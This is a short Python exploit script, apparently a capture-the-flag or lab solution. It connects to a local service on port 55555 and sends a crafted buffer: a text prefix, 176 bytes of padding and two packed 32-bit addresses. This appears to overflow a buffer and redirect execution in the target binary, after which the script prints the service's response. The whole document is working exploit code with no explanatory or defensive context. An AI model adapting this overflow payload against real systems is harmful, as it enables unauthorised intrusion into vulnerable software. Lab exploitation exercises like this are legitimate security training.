#!/usr/bin/env python3
import socket
import time
import struct

s = socket.socket()
s.settimeout(15)
s.connect(('127.0.0.1', 55555))
time.sleep(1); s.recv(1024)
s.send(b'let me hack you ' + b'A'*176 + struct.pack('<I', 0x0804c03c) + b'$' + struct.pack('<I', 0x080494e1) + b'\n')
time.sleep(8)
print(s.recv(65536).decode(errors='replace'))
s.close()